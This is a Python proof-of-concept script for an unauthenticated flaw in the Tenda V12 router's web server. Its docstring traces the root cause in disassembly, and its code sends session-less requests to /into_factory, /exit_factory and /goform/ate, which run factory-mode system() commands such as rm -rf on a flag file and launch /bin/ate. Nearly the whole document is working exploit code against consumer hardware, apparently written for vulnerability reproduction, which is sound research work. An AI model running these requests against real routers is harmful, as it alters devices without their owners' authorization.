#!/usr/bin/env python3
"""VULN-v12-misc-factory - Tenda V12 V56.1.1.11 pre-auth factory endpoints.

Root cause (vendor /bin/boa, unmodified, MIPS32 BE, process_header_end 0x41b154):
  process_header_end() calls translate_uri() and then checks three substrings on
  the request path BEFORE it reaches the authorization gate:

      0041b224  strstr(path, "/goform/ate")    -> 0x41b258: va_cmd("/bin/ate",
                                                              NULL, NULL)
                                                 + ATE page "load mfg success."
      0041b34c  strstr(path, "/exit_factory")  -> 0x41b380: req_write
                                                 "exit_factory success\\r\\n" +
                                                 4x system():
                                                   rm -rf /var/resv/ateflag
                                                   echo  RFTestFlag= >> ...
                                                   echo  ThroughputTestFlag=  >> ...
                                                   echo  FinishTestFlag=2021... >> ...
      0041b470  strstr(path, "/into_factory")  -> 0x41b4a4: req_write
                                                 "into_factory success\\r\\n" +
                                                 system("rm -rf /var/resv/ateflag")

  Only after those three branches does the function reach
      auth_authorize(request)          (0x41b594)
  and return 0 (request already answered) from each factory branch, so a request
  to any path whose string contains one of the three substrings is answered
  without any session.  The test is strstr(), i.e. a substring match: the marker
  can be anywhere in the path and no file has to exist.

  The three branches are also the only pre-auth code in process_header_end that
  calls system()/va_cmd(); the responses below are written by those branches
  (they carry no HTTP status line, which is the vendor handler style).

What this PoC checks (every request carries X-Repro-Nonce):
  1. control: unauth GET /xinto_factory  -> 302 /admin/login.asp
  2. control: unauth GET /xexit_factory  -> 302 /admin/login.asp
  3. control: unauth GET /xgoform/ate    -> 302 /admin/login.asp
  4. trigger: unauth GET /into_factory   -> raw body "into_factory success"
  5. trigger: unauth GET /exit_factory   -> raw body "exit_factory success"
  6. trigger: unauth GET /goform/ate     -> raw body "load mfg success."
     (ATE page written by the /goform/ate branch after va_cmd("/bin/ate"))
  7. control: unauth GET /easySet.html   -> 302 /admin/login.asp (we never
     logged in; the factory URLs work from the unauthenticated state)

Usage:
    python3 poc/vuln-v12-misc-factory.py --target http://127.0.0.1:56828
    REPRO_NONCE=RV-... python3 poc/vuln-v12-misc-factory.py --target 127.0.0.1 --port 56828
"""
import argparse
import json
import os
import secrets
import socket
import sys
import traceback

LOGIN_LOC = "/admin/login.asp"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


_TOKEN = None


def token():
    global _TOKEN
    if _TOKEN is None:
        _TOKEN = nonce() or ("LOCAL-" + secrets.token_hex(8))
    return _TOKEN


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(req)
        data = b""
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return Resp(data)


def get(host, port, path):
    return http_raw(host, port, "GET", path)


def is_login_redirect(r):
    return r.status == 302 and LOGIN_LOC in r.location


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if args.target.startswith("http://") or args.target.startswith("https://"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if "/" in rest:
            rest = rest.split("/", 1)[0]
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        else:
            host = rest
    elif port is None and args.target.count(":") == 1:
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    print("target=%s port=%d nonce=%s" % (host, port, nonce() or "<none>"))

    tok = token()
    print("token=%s" % tok)
    checks = Checks()

    # ── controls: the same names without the leading '/' of the marker stay gated ──
    for p in ("/xinto_factory", "/xexit_factory", "/xgoform/ate"):
        r = get(host, port, p)
        checks.add("control: unauth GET %s -> 302 login" % p, is_login_redirect(r),
                   "status=%s location=%s" % (r.status, r.location))

    # ── trigger 1: /into_factory (system("rm -rf /var/resv/ateflag")) ──
    r = get(host, port, "/into_factory")
    checks.add("trigger: unauth GET /into_factory -> 'into_factory success'",
               b"into_factory success" in r.raw,
               "raw[:80]=%r" % r.text(80))

    # ── trigger 2: /exit_factory (4x system(): rm + echo >> /var/resv/ateflag) ──
    r = get(host, port, "/exit_factory")
    checks.add("trigger: unauth GET /exit_factory -> 'exit_factory success'",
               b"exit_factory success" in r.raw,
               "raw[:80]=%r" % r.text(80))

    # ── trigger 3: /goform/ate (va_cmd("/bin/ate") + ATE page) ──
    r = get(host, port, "/goform/ate")
    checks.add("trigger: unauth GET /goform/ate -> ATE page 'load mfg success.'",
               b"load mfg success." in r.raw,
               "raw[:120]=%r" % r.text(120))

    # ── control: still unauthenticated (never logged in) ──
    r = get(host, port, "/easySet.html")
    checks.add("control: unauth GET /easySet.html -> 302 login (never logged in)",
               is_login_redirect(r),
               "status=%s location=%s" % (r.status, r.location))

    ok = checks.all_ok
    if args.json:
        print(json.dumps({"checks": checks.items, "token": tok}, ensure_ascii=False, indent=2))
    evidence = (
        "unauth GET /xinto_factory -> 302 login; unauth GET /into_factory -> "
        "'into_factory success'; unauth GET /exit_factory -> 'exit_factory success'; "
        "unauth GET /goform/ate -> 'load mfg success.' ATE page; /easySet.html "
        "stays 302 (never logged in) token=%s" % tok
    )
    finish("PASS" if ok else "FAIL", evidence)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
